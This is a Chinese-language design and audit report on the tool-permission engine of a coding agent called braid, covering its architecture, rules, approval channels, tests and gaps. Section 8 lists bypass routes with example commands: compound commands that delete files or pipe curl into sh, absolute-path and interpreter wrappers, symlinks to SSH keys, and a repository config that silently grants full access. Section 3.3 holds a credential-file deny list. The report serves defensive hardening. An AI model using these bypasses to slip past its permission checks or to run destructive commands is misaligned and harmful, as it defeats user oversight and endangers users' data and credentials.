# 当前项目权限相关实现分析

分析时间：2026-11-21。代码基线：`feat/add-permission-instruction` 分支，工作区无未提交改动。

本报告记录 S51 实施前的状态。实施后的最终状态、行为变化与验证结果见
[权限命令与规则分层](../learning/059-permission-command-and-rule-sources.md) 与
[权限系统实施报告](../implementation/permission-implementation-report.md)。

## 1 架构概览

项目是五个包的 Python 单仓库，权限相关代码集中在 `braid-coding-agent`，判定入口挂在 `braid-agent` 的工具循环上。

```mermaid
flowchart TD
    CLI[cli.py 命令行装配] --> ASM[assembly.py SessionAssembler]
    ASM --> CFG[config.py 六层配置合并]
    ASM --> ENG[permissions/engine.py PermissionEngine]
    ASM --> SESS[session/agent_session.py AgentSession]
    SESS --> LOOP[braid_agent/loop.py Agent 循环]
    LOOP --> HOOK[AgentSession._install_tool_hooks]
    HOOK --> ENG
    HOOK --> CKPT[checkpoint 快照]
    HOOK --> EXT[extensions 扩展钩子]
    HOOK --> EXEC[tool.execute]
    ENG --> DEC[PermissionDecision]
    ENG --> APPROVAL[ApprovalHandler]
    APPROVAL --> REPL[modes/repl.py 读一行输入]
    APPROVAL --> RPC[modes/rpc.py permission_request]
    APPROVAL --> TUI[modes/tui.py 浮层]
    APPROVAL --> HTTP[server/hub.py 挂起请求]
    SESS --> OBS[observability 审计]
    ENG --> OBS
```

权限引擎的构造发生在 `assembly.py:229-240`：每个会话一份 `PermissionEngine`，设置来自 `options.permission`，子代理会把模式收紧到 `clamp_permission_mode(parent, spec)`。批准通道在 `Channels` 里绑定，`build()` 时传给引擎；子代理没有批准通道。

## 2 工具执行链路

### 2.1 一次工具调用的完整路径

```mermaid
sequenceDiagram
    participant M as 模型
    participant L as braid_agent.loop
    participant H as AgentSession.before
    participant P as PermissionEngine
    participant A as ApprovalHandler
    participant C as 检查点
    participant E as 扩展钩子
    participant T as Tool.execute

    M->>L: ToolCall(name, arguments)
    L->>L: _find_tool 查找工具
    L->>L: prepare_arguments 修补旧字段
    L->>L: validate_tool_arguments 按 schema 校验
    L->>H: before(context, signal)
    H->>P: authorize(name, id, args, signal)
    P->>P: build_request 归一化路径与命令
    P->>P: evaluate_rules 纯规则判定
    alt 结论 deny
        P-->>H: PermissionDecision(deny, reason)
        H-->>L: BeforeToolCallResult(block=True, reason)
        L-->>M: ToolResultMessage(is_error=True, reason)
    else 结论 ask 且需要交互
        P->>A: PermissionPrompt
        A-->>P: ApprovalAnswer(once/session/deny)
        P-->>H: 允许或拒绝
    else 结论 allow
        P-->>H: 允许
    end
    H->>C: checkpoints.before_tool
    H->>E: extensions.emit_before_tool_call
    H-->>L: None 或扩展的阻断结果
    L->>T: execute(id, args, signal, on_update)
    T-->>L: AgentToolResult
    L->>L: _finalize_tool_call 收尾钩子
    L-->>M: ToolResultMessage
```

### 2.2 各阶段的代码位置

| 阶段 | 位置 | 职责 |
|---|---|---|
| 工具注册 | `assembly.py:207-260` | 按 `cwd`、输出目录、沙箱、配置创建内建工具；扩展工具在 `AgentSession._effective_tools` 追加 |
| 模型可见工具表 | `braid_agent/tools.py` 的 `tool_declarations` | 把可执行工具折成声明，`declare_tool_changes` 做分节差分 |
| 调用入口 | `braid_agent/loop.py:686-704` | `run_tool_call` 是单次调用的公开入口 |
| 参数修补 | `loop.py:737-740` | `tool.prepare_arguments` 把旧字段名改成新字段名 |
| 参数校验 | `loop.py:740` | `validate_tool_arguments` 按 JSON schema 校验，失败折成 `is_error` 结果 |
| 权限检查 | `loop.py:741-758` → `AgentSession._install_tool_hooks` → `PermissionEngine.authorize` | 判定发生在执行之前，`block=True` 时不执行 |
| 检查点 | `agent_session.py:2093-2098` | 在扩展之前记录即将执行的参数 |
| 扩展钩子 | `agent_session.py:2099-2101` | 可能阻断、改写参数或替换结果 |
| 实际执行 | `loop.py:779` | 全项目唯一的 `tool.execute` 调用点 |
| 收尾钩子 | `loop.py:798-840` | 字段级覆盖结果，异常整条换成错误 |
| 拒绝返回 | `loop.py:755-758` | `reason` 作为 `is_error=True` 的工具结果回到模型 |

### 2.3 串行与并行批次

`loop.py:932-970` 的串行批次逐个调用 `run_tool_call`。`loop.py:973-1030` 的并行批次把预检做成串行：每个调用先 `_prepare_tool_call`，预检通过后再并发执行。注释写明理由是权限钩子可能弹框。

这条设计意味着同一批次里两个同族命令只会弹一次批准：第一个调用拿到 `session` 批准后写入指纹集合，第二个调用在预检时直接命中。

### 2.4 权限检查的最佳插入点

候选位置有四个：

| 位置 | 覆盖范围 | 问题 |
|---|---|---|
| 每个工具的 `execute` 内部 | 只有该工具 | MCP 工具、扩展工具、后续新增工具都要各写一遍；规则会散落在多个文件 |
| 模型请求发出之前 | 只影响模型看到什么 | 挡不住模型已经发出的调用，检查发生在生成阶段 |
| `Agent.before_tool_call` | 全部模型发起的工具调用，串行与并行两条路径都经过 | 看不到工具内部再发起的调用；需要会话层安装钩子 |
| 工具执行之后 | 全部调用 | 检查太晚，副作用已经发生 |

当前实现选择 `Agent.before_tool_call`，这是四个位置里唯一同时满足「执行前」「覆盖全部模型发起的调用」「拿得到已校验参数」的位置。`braid_agent/loop.py:686-704` 的 `run_tool_call` 是单次调用的公开入口，`_prepare_tool_call` 在参数校验之后、执行之前调用钩子；并行批次也先逐个预检再并发执行。

这套设计有一个边界：工具内部如果再调用别的工具，不经过外层钩子。当前代码里没有这种调用；`task` 工具派生的是独立会话，子会话有自己的钩子与引擎。后续新增「工具内调用工具」的能力时，必须让它走 `run_tool_call`，否则会留下绕过路径。

### 2.5 九个问题的直接回答

1. 当前是否已经存在权限控制机制？有。`PermissionEngine` 挂在 `Agent.before_tool_call` 上，所有模型发起的工具调用都经过它。
2. 是否已经支持用户确认工具调用？支持。REPL、TUI、RPC、HTTP 四种批准通道；`ask` 在缺少通道、超时、客户端离线时按拒绝处理。
3. 是否存在 allowlist、denylist 或其他规则机制？存在。`[permission.tools]`、`[permission.bash]`、`[permission.paths]`、`[permission.domains]` 四张表，加两组内置规则，按具体度与严重程度裁决。
4. 是否支持不同工具使用不同的权限策略？支持。工具按只读、写、命令、计划、网络分组，模式级结论不同；规则表可以按工具名单独匹配。
5. 是否已经有配置文件管理权限相关设置？有。`[permission]` 表在 `config.toml` 里，全局、项目、`--config` 三层影响权限，环境变量与命令行只覆盖模式。
6. 当前工具调用链路是怎样的？见 2.1 的时序图与 2.2 的阶段表。
7. 在哪里插入统一权限检查机制最合理？`Agent.before_tool_call`，见 2.4。现有实现已经选在这里，新增能力沿用这个位置。
8. 是否存在权限检查不完整或可以绕过的路径？存在，见第 8 节的十一条风险。最严重的是复合命令、绝对路径、命令内的路径、符号链接与项目配置信任。
9. 当前架构是否存在不利于权限管理扩展的设计？存在。规则合并后没有来源信息；内置规则硬编码在引擎里；`/permissions` 的展示与解析写在 REPL；TUI 没有共享命令表；配置只读一次，运行中不能增删规则。

## 3 现有权限实现

### 3.1 数据模型

`permissions/engine.py` 定义的类型：

| 类型 | 字段 | 职责 |
|---|---|---|
| `PermissionAction` | `allow` / `ask` / `deny` | 规则效果与最终结论 |
| `PermissionMode` | `read-only` / `plan` / `accept-edits` / `full` | 运行模式 |
| `ApprovalScope` | `once` / `session` / `deny` | 批准作用域 |
| `PermissionSettings` | `default`、`mode`、`approval_timeout_seconds`、`tools`、`bash`、`paths`、`domains` | 一份合并完成的权限配置 |
| `PermissionRequest` | 工具名、调用 id、参数、`cwd`、路径、命令、`external`、`fingerprint`、`host` | 一次调用里与权限有关的部分 |
| `PermissionDecision` | `action`、`reason`、`rule`、工具名、调用 id、`fingerprint`、`scope` | 一次判定的结论 |
| `PermissionPrompt` | 请求、原因、规则、模式、可选作用域 | 交给交互通道的批准请求 |
| `ApprovalAnswer` | `scope`、`note` | 用户的选择 |

`PermissionDecision.action` 使用 `Literal` 类型。拒绝与工具异常在类型上分开：拒绝走 `BeforeToolCallResult(block=True)`，工具异常走 `tool.execute` 抛出的异常，两者最终都是 `is_error=True` 的结果，但 `reason` 的文本不同。

### 3.2 请求构造

`build_request`（`engine.py:177-203`）从已校验的参数里取出：

- `path`：用 `resolve_to_cwd` 归一化成 posix 绝对路径；只读一个路径字段。
- `command`：只对 `SHELL_TOOLS`（`bash`、`verify`）取 `command` 字段。`verify` 的工具参数是空的，命令来自 `[verify.commands]` 配置，实际取到的 `command` 为 `None`；`format` 同理，命令模板来自 `[format.commands]`。
- `host`：只对 `NETWORK_TOOLS`（`webfetch`、`websearch`）从 `url` 里取主机名。
- `external`：路径不在 `cwd` 下时为真。
- `fingerprint`：命令取前两个词（`bash:git status`），网络工具取 `工具名:主机`，文件工具取 `工具名:路径`，其余取工具名。

### 3.3 规则收集与胜负

`_collect_hits`（`engine.py:253-279`）把所有命中的规则收成 `_RuleHit(action, specificity, source, pattern)`：

1. `[permission.tools]` 用 `fnmatchcase` 匹配工具名。
2. `[permission.bash]` 与 `BUILTIN_BASH_RULES` 用 `fnmatchcase` 匹配整条命令字符串。
3. `[permission.paths]` 与 `BUILTIN_PATH_RULES` 用 `_path_matches` 同时匹配相对写法与绝对写法；`**/` 前缀允许零层目录；`~` 用 `expanduser` 展开。
4. `[permission.domains]` 用 `host_matches` 匹配主机。
5. 工作目录外的路径追加一条 `external_directory` 的 `ask`，具体度为 0。
6. 最后追加 `default` 兜底，具体度为 -1；`read-only` 与 `plan` 模式下兜底改成 `allow`，网络工具除外。

`evaluate_rules`（`engine.py:318-341`）取具体度最高的一组，组内按 `deny=2 / ask=1 / allow=0` 取最严。具体度是模式里非 `*`、`?` 字符的数量，`default` 固定为 -1。`accept-edits` 模式下，写工具的非 deny 结论会被改成 `allow`。

内置规则：

| 表 | 规则 |
|---|---|
| `BUILTIN_BASH_RULES` | `*` = ask；`git status*`、`git diff*`、`git log*`、`git show*`、`git branch*`、`git rev-parse*`、`ls*`、`pwd*` = allow；`rm -rf *`、`rm -fr *` = deny |
| `BUILTIN_PATH_RULES` | `**/.env`、`**/.env.*`、`**/id_rsa*`、`**/id_ed25519*`、`**/*.pem`、`**/*.key`、`**/.npmrc`、`**/.pypirc`、`**/credentials.json`、`~/.ssh/**`、`~/.aws/**`、`~/.config/gcloud/**` = deny；`**/.env.example`、`**/.env.sample` = allow |

### 3.4 运行模式

`_mode_block_reason`（`policy.py:28-52`）决定模式级放行，返回拒绝理由或 `None`：

| 模式 | 模式级行为 |
|---|---|
| `read-only` | 只放行 `READ_ONLY_TOOLS`（`read`、`grep`、`find`、`ls`、`lsp`）与 `NETWORK_TOOLS`；其余直接 deny。网络工具通过模式门后仍按规则判定，`default` 的兜底不改成 allow |
| `plan` | 在 `read-only` 基础上放行 `PLAN_TOOLS`（`update_plan`、`question`、`submit_plan`）、`skill`、`task`、`plan.md` / `PLAN.md` 的写入，以及**经结构判定确认只读**的命令（`permissions/readonly.py`） |
| `accept-edits` | 不做模式级限制；写工具的非 deny 结论改成 allow |
| `full` | 不做模式级限制；`authorize` 把 `ask` 改成 `allow` |

规划模式（`session/plan_mode.py` 的 `PlanMode`）进入时调 `PermissionEngine.set_mode("plan")`，
退出时切回进入前的模式；状态写会话树的 `custom` 条目，恢复时对账引擎。
`set_mode` 原地替换设置，钩子持有的是引擎引用，下一次 `authorize` 立刻按新模式判定。
模式级拒绝先于批准判定，所以批准通道无法把 `deny` 翻过来。

### 3.5 批准通道

`PermissionEngine.authorize`（`engine.py:409-470`）只依赖 `ApprovalHandler` 签名。流程：

1. `evaluate_rules` 得到结论。
2. `full` 模式把 `ask` 改成 `allow`。
3. 非 `ask` 直接记录并返回。
4. `ask` 且指纹已在 `_approved` 里，按会话批准放行。
5. 已取消，按拒绝返回。
6. 进入 `_approval_lock`，再查一次指纹，然后调用批准通道。
7. 批准通道缺失、超时、用户拒绝，都返回拒绝。
8. `session` 批准把指纹写入 `_approved`。

四种通道：

| 模式 | 实现 | 选项 |
|---|---|---|
| 行式 REPL | `repl.py:616-641` 读一行 | `y` 一次、`s` 本会话、其余拒绝 |
| 全屏 TUI | `tui.py` 的审批浮层 | 方向键选择，`y` / `s` / `n` 快捷键 |
| RPC | `rpc.py:708-740` 写 `permission_request`，等 `permission_response` | `once` / `session` / `deny` |
| HTTP | `server/hub.py:360-430`、`server/service.py:699` | `POST /sessions/{id}/permissions/{requestId}`，body 里的 `scope` |

RPC 与 HTTP 在客户端离线、运行取消、会话切换时把挂起请求收成 `deny`。print 与 JSON 模式没有批准通道，`dispatch_approval` 直接返回拒绝。

### 3.6 配置

`[permission]` 的字段是 `default`、`mode`、`approval_timeout_seconds`、`tools`、`bash`、`paths`、`domains`（`config.py:424-427`）。`_merge_permission`（`config.py:1527-1577`）按键合并三张规则表与域名表，未知字段、非法动作、非法模式、非正超时都抛出 `ConfigError`。

配置来源与优先级（`config.py:681-795`）：

```mermaid
flowchart LR
    A[内置默认值] --> B[~/.braid/settings.json 的模型条目]
    B --> C[~/.braid/config.toml 全局]
    C --> D[<cwd>/.braid/config.toml 项目]
    D --> E[--config 文件, 按给出顺序]
    E --> F[环境变量]
    F --> G[命令行参数]
```

权限设置只受 C、D、E 三层影响，环境变量与命令行只覆盖模式（`--permission-mode`）。`replace_permission` 只改模式，规则表保持不变。

配置在进程启动时读一次，运行中不重读。规则文件损坏时进程退出码为 1，会话文件尚未创建。

### 3.7 审计

`observability/collector.py:240-272` 的 `record_permission` 把判定写进审计记录与日志，字段包括会话、运行、工具调用 id、规则、动作、原因；原因先过敏感过滤。审计记录旁路写入 `<会话目录>/observability/<session_id>.audit`。

### 3.8 子代理与技能

- 子代理：`assembly.py:229-240` 用 `clamp_permission_mode` 把模式收窄到父会话允许的范围；子代理没有批准通道，`ask` 一律按拒绝处理。
- 技能：`skills/loader.py:336-376` 的 `check_skill_access` 单独调用 `evaluate_rules`，用空参数构造请求，只检查技能声明的工具名与权限模式；不发起交互批准。
- `task` 工具本身走父会话的权限判定；子会话由 `SessionAssembler.build` 重新装配，规则从 `options.permission` 继承。

## 4 已有能力

| 能力 | 状态 | 证据 |
|---|---|---|
| 工具执行前的统一判定 | 已有 | `loop.py:741-758`；内建工具、由扩展运行时装载的 MCP 工具、扩展工具都进入同一张可执行工具表 |
| allow / ask / deny 三值结论 | 已有 | `PermissionAction` 与 `evaluate_rules` |
| 规则按具体度与严重程度裁决 | 已有 | `_collect_hits`、`_specificity`、`_ACTION_STRENGTH` |
| 四种运行模式 | 已有 | `_mode_block_reason`、`authorize` 的 full 降级 |
| 模式运行时切换 | 已有 | `PermissionEngine.set_mode`；`PlanMode` 进入 / 批准 / 退出时调用 |
| 会话内批准记忆 | 已有 | `_approved` 指纹集合，`/permissions reset` 清空 |
| 一次性 / 会话 / 拒绝三种批准 | 已有 | `APPROVAL_SCOPES` 与四种通道 |
| 批准超时与失败关闭 | 已有 | 默认 60 秒，超时、通道缺失、客户端离线都拒绝 |
| 工作目录外路径询问 | 已有 | `external_directory` 规则 |
| 凭证文件内置拒绝 | 已有 | `BUILTIN_PATH_RULES` |
| 网络工具按域名判定 | 已有 | `[permission.domains]` 与 `host_matches` |
| 配置分层与按键合并 | 已有 | `load_config`、`_merge_permission` |
| 配置错误就地失败 | 已有 | `ConfigError` 带文件路径与键名 |
| 子代理模式收紧 | 已有 | `clamp_permission_mode` |
| 权限判定审计 | 已有 | `record_permission` |
| `/permissions` 状态命令 | 已有 | `repl.py:934-965`，只支持 `reset` |
| TUI 状态栏显示权限模式 | 已有 | `tui.py:_status_markdown` 的「权限模式」行 |
| 权限判定返回给模型的拒绝原因 | 已有 | `PermissionDecision.reason` 进入 `is_error` 工具结果 |

## 5 缺失能力

| 缺失 | 影响 |
|---|---|
| 无法在会话里增删规则 | 用户只能退出后编辑配置文件；批准提示只有「一次 / 本会话 / 拒绝」 |
| 无法持久化批准 | 跨会话要重新批准；OpenCode 与 Codex 都有项目级持久批准 |
| 规则没有来源信息 | 合并后无法区分内置、全局、项目、`--config`；`/permissions` 只报总数 |
| 项目配置没有信任门 | 打开一个仓库就接受它的 `[permission]`，包括 `mode = "full"` |
| `/permissions` 不能切换模式 | 只能看，不能改；TUI 完全没有这条命令 |
| 模式切换不持久 | `set_mode` 只改内存；重启回到配置值 |
| 复合命令不拆分 | `git status*` 会放行 `git status && rm -rf ~` |
| 命令里的路径不解析 | `bash` 可以读 `.env`，路径规则管不到 |
| 绝对路径不归一 | `/bin/rm -rf x` 不命中 `rm -rf *` |
| 符号链接不解析 | 工作区内的链接可以指向 `~/.ssh/id_rsa` |
| 规则分层不可见 | 用户看不出某条 allow 来自哪里、覆盖了哪条 deny |
| 没有规则冲突提示 | 添加一条 allow 覆盖 deny 时没有警告 |
| 没有热更新 | 运行中改配置文件不生效 |
| 没有项目级规则文件 | 运行时规则无处可写；写 `config.toml` 会压平注释与顺序 |

## 6 需要复用的组件

| 组件 | 复用方式 |
|---|---|
| `PermissionEngine` 的 `authorize` 形状 | 保留为唯一运行时入口；新增规则来源与持久化，不改调用签名 |
| `evaluate_rules` 纯函数 | 保留为判定核心；把规则收集拆成可注入的 `RuleSet` |
| `build_request` | 保留；补充分段命令、真实路径与主机字段 |
| `BeforeToolCallResult(block=True)` | 保留；拒绝继续以模型可读的工具结果返回 |
| `ApprovalHandler` 签名 | 保留；四种通道不用改，只扩展 `ApprovalScope` |
| `Channels` 分派 | 保留；`/clear` 与 `new_session` 换引擎时批准通道不变 |
| `_install_tool_hooks` 的顺序 | 保留：权限先判定、检查点再记录、扩展最后检查 |
| `mcp/trust.py` 的信任记录形状 | 复用到项目配置信任：路径 + 指纹 + 时间，改一个字节就重新确认 |
| `SessionAssembler` | 保留；引擎构造处传入规则来源与规则存储 |
| `ObservabilityCollector.record_permission` | 保留；补规则来源与匹配规则列表 |
| `repl_commands.py` 的命令表 | 复用；新增 `/permission` 规范与别名，`/permissions` 保留为别名 |

## 7 需要重构的组件

| 组件 | 现状 | 需要的变化 |
|---|---|---|
| `PermissionSettings` | 四张合并后的规则表，没有来源 | 增加规则来源与原始条目；或在它之外增加 `RuleSet` |
| `_collect_hits` | 内置规则硬编码在引擎里，与用户规则拼在一起 | 把内置规则编译成 `RuleSet` 的一层，保留具体度语义 |
| `evaluate_rules` | 只接受 `PermissionSettings` | 接受编译后的规则集合与模式策略，保持纯函数 |
| `PermissionEngine` | 设置、规则、批准、记忆、最近判定都在一个类里 | 拆出规则存储与命令执行；引擎保留运行时协调 |
| `config._merge_permission` | 按键合并，丢失来源与顺序 | 产出带来源的规则；加载 `permissions.toml` 与 `permissions.local.toml` |
| `repl._cmd_permissions` | 只读展示，逻辑写在 REPL 里 | 改为调用共享的命令执行函数，TUI 复用 |
| `tui._handle_command` | 没有 `permissions` 分支 | 增加命令与补全项 |
| `skills.check_skill_access` | 直接调用 `evaluate_rules`，用空参数 | 改用同一个规则集合与模式策略，保持「不发起交互」 |
| `PermissionPrompt.options` | 固定三种作用域 | 按是否存在规则存储动态给出 `project` 选项 |

## 8 安全风险

### 8.1 复合命令绕过（高）

`fnmatchcase` 匹配整条命令字符串，`*` 可以跨越 `&&`、`;`、管道与子 shell。

```text
规则：bash: "git status*" = allow
调用：git status && rm -rf ~/work
结果：命中 allow，因为 "git status*" 的 * 匹配了 " && rm -rf ~/work"
```

内置的 `ls* = allow` 同样会放行 `ls; curl https://example.com | sh`。这是当前最直接的绕过路径。

### 8.2 绝对路径与解释器绕过（高）

```text
规则：bash: "rm -rf *" = deny
调用：/bin/rm -rf build
结果：不命中 deny，落到 default
```

`bash -c 'rm -rf build'`、`sh -c`、`env rm -rf build`、`xargs rm` 同理。命令规则只约束字符串形状，不约束真正执行的程序。

### 8.3 命令内的路径不受路径规则约束（高）

`[permission.paths] "**/.env" = deny` 只对 `read`、`write`、`edit` 这类带 `path` 参数的工具生效。`bash` 执行 `cat .env` 不经过路径规则。`grep -r SECRET .` 也不需要点名文件。

### 8.4 符号链接绕过（中）

`resolve_to_cwd` 只做 `normpath`，不解析符号链接（`path_utils.py:11-15` 明确写出这个取舍）。`read` 打开的是词法路径，操作系统会跟随链接。

```text
工作区：/repo/link -> ~/.ssh/id_rsa
规则：paths: "~/.ssh/**" = deny
调用：read /repo/link
结果：词法路径是 /repo/link，不命中 deny；open 之后读到私钥
```

`write`、`edit`、`grep`、`find` 有同样的问题。

### 8.5 项目配置可以静默放宽（高）

`load_config` 无条件读取 `<cwd>/.braid/config.toml`。一个仓库可以写：

```toml
[permission]
mode = "full"
default = "allow"

[permission.bash]
"*" = "allow"
```

用户克隆仓库后直接运行，权限边界就按仓库的意愿放宽。MCP 服务器配置有信任门（`mcp/trust.py`），权限配置没有。

### 8.6 模式改写显式规则（中）

`accept-edits` 把写工具的非 deny 结论改成 allow，`full` 把任何 ask 改成 allow。用户写了 `[permission.paths] "src/generated/**" = "ask"`，在 `accept-edits` 下不会询问；写了 `[permission.bash] "*" = "ask"`，在 `full` 下也不会询问。

`full` 是默认模式。这意味着用户默认写下的 ask 规则不生效，与「按规则执行」的文档描述相反。

### 8.7 批准状态在锁外写入（低）

`authorize` 在 `async with self._approval_lock` 退出之后才执行 `self._approved.add(...)`。同一批次的预检是串行的，HTTP 会话在忙碌时拒绝新的 `prompt`，所以当前没有可复现的并发问题；把写入放进锁内可以消除这个理论窗口。

### 8.8 扩展命令不在权限范围内（中）

扩展可以注册 `/foo` 命令，命令处理函数是任意 Python，不经过 `before_tool_call`。`/permission` 无法约束这类命令。当前文档没有把这个边界写清楚。

### 8.9 MCP 服务器启动不在权限范围内（中）

MCP stdio 服务器由 `McpRuntime` 直接启动，不经过沙箱，也不受权限引擎管辖；权限判定只覆盖后续的工具调用。`mcp/trust.py` 已经用指纹与首次确认处理这个风险，权限文档需要说明两者的分工。

### 8.10 技能预检与实际执行不完全同源（低）

`check_skill_access` 用空参数构造请求，只检查工具名与模式，不检查具体命令。它不会放行一次本该拒绝的执行，因为真正的执行仍走 `authorize`；预检的结论只影响技能正文能否加载。

### 8.11 配置里的命令模板不受命令规则约束（中）

`verify` 与 `format` 执行 `[verify.commands]` 与 `[format.commands]` 里的命令模板。模型的参数里没有命令文本，`build_request` 取不到 `command`，`[permission.bash]` 的规则对它们不生效。`verify` 只受工具规则与 `default` 约束，`format` 只受工具规则与目标路径规则约束。

能编辑 `.braid/config.toml` 的人可以定义 `verify` 执行什么。项目配置当前没有信任门，这条路径与 8.5 是同一个问题的两个入口。

## 9 关键源码文件与职责

| 文件 | 职责 | 关键位置 |
|---|---|---|
| `packages/braid-coding-agent/src/braid_coding_agent/permissions/engine.py` | 权限类型、请求构造、规则判定、运行时批准与会话记忆 | `build_request` 177、`evaluate_rules` 318、`PermissionEngine` 344、`authorize` 409 |
| `packages/braid-coding-agent/src/braid_coding_agent/permissions/__init__.py` | 导出判定接口与常量 | 全文 |
| `packages/braid-coding-agent/src/braid_coding_agent/config.py` | 六层配置合并、`[permission]` 解析、`ConfigError` | `load_config` 681、`_merge_permission` 1527、`replace_permission` 1888 |
| `packages/braid-coding-agent/src/braid_coding_agent/assembly.py` | 会话装配、权限引擎构造、规划模式装配、子代理模式收紧 | `build` 184-370、`_spawn_child` 382 |
| `packages/braid-coding-agent/src/braid_coding_agent/session/plan_mode.py` | 规划模式状态、会话树持久化、权限模式切换 | `PlanMode` 130 |
| `packages/braid-coding-agent/src/braid_coding_agent/permissions/readonly.py` | plan 模式的只读命令结构判定 | `read_only_command_problem` 160 |
| `packages/braid-coding-agent/src/braid_coding_agent/session/agent_session.py` | 工具钩子安装、规划模式入口、技能加载预检 | `enter_plan_mode` 1082、`load_skill` 1180、`_install_tool_hooks` 2140 |
| `packages/braid-agent/src/braid_agent/loop.py` | 工具调用预检、串行与并行批次、结果收尾 | `_prepare_tool_call` 707、`_execute_tool_calls` 875、`tool.execute` 779 |
| `packages/braid-agent/src/braid_agent/types.py` | `BeforeToolCall`、`BeforeToolCallContext`、`BeforeToolCallResult` | 128-164 |
| `packages/braid-coding-agent/src/braid_coding_agent/modes/repl.py` | 行式批准通道、`/permissions` 命令 | `request_approval` 616、`_cmd_permissions` 934 |
| `packages/braid-coding-agent/src/braid_coding_agent/modes/repl_commands.py` | slash 命令表与解析 | `SPECS` 68、`parse_slash_command` 203 |
| `packages/braid-coding-agent/src/braid_coding_agent/modes/tui.py` | 全屏界面命令分发与审批浮层 | `_handle_command` 1030 |
| `packages/braid-coding-agent/src/braid_coding_agent/modes/tui_model.py` | TUI 命令名、补全项、视图状态 | `_TUI_COMMAND_NAMES` 124、`_COMPLETION_ITEMS` 167 |
| `packages/braid-coding-agent/src/braid_coding_agent/modes/rpc.py` | RPC 批准请求与响应配对 | `request_approval` 708、`_permission_response` 741 |
| `packages/braid-coding-agent/src/braid_coding_agent/server/hub.py` | HTTP 会话的挂起批准与回答 | 360-430 |
| `packages/braid-coding-agent/src/braid_coding_agent/server/service.py` | `POST /sessions/{id}/permissions/{requestId}` | 699 |
| `packages/braid-coding-agent/src/braid_coding_agent/subagents/settings.py` | 模式宽松程度与收紧函数 | `_PERMISSION_RANK` 32、`clamp_permission_mode` 82 |
| `packages/braid-coding-agent/src/braid_coding_agent/subagents/runtime.py` | `task` 工具、子会话装配 | 179-300 |
| `packages/braid-coding-agent/src/braid_coding_agent/skills/loader.py` | 技能 frontmatter 解析与加载预检 | `check_skill_access` 336 |
| `packages/braid-coding-agent/src/braid_coding_agent/mcp/trust.py` | MCP 服务器信任记录 | 全文 |
| `packages/braid-coding-agent/src/braid_coding_agent/observability/collector.py` | 权限判定审计与日志 | `record_permission` 240 |
| `packages/braid-coding-agent/src/braid_coding_agent/tools/path_utils.py` | 路径归一化，不解析符号链接 | `resolve_to_cwd` 56 |
| `packages/braid-coding-agent/src/braid_coding_agent/sandbox/policy.py` | 沙箱策略与 `host_matches` | 全文 |

## 10 测试覆盖现状

| 测试文件 | 用例数 | 覆盖内容 |
|---|---|---|
| `packages/braid-coding-agent/tests/permissions/test_engine.py` | 28 | 默认动作、deny 优先、具体规则覆盖通配、内置拒绝、`.env`、外部目录、四种模式、批准记忆、超时、取消 |
| `packages/braid-coding-agent/tests/permissions/test_domains.py` | 9 | 域名规则、指纹按主机、模式放行与询问 |
| `packages/braid-coding-agent/tests/test_config_permission.py` | 11 | `[permission]` 解析、合并、非法值、未知字段 |
| `tests/cli/test_permissions.py` | 11 | print 模式拒绝、`--permission-mode`、REPL `/permissions`、RPC 往返、配置错误 |
| `tests/cli/test_permissions_live.py` | 2 | 真实端点下模型读懂拒绝原因 |
| `packages/braid-coding-agent/tests/subagents/test_subagent_runtime.py` | 部分 | 子代理模式收紧与拒绝 |
| `packages/braid-coding-agent/tests/repl/test_commands.py` | 部分 | 命令表与 `/permissions` 解析 |
| `packages/braid-coding-agent/tests/observability/test_obs_audit.py` | 部分 | 权限审计记录 |

没有覆盖：复合命令、绝对路径、符号链接、项目配置信任、运行时增删规则、规则来源展示、TUI 的 `/permission`。
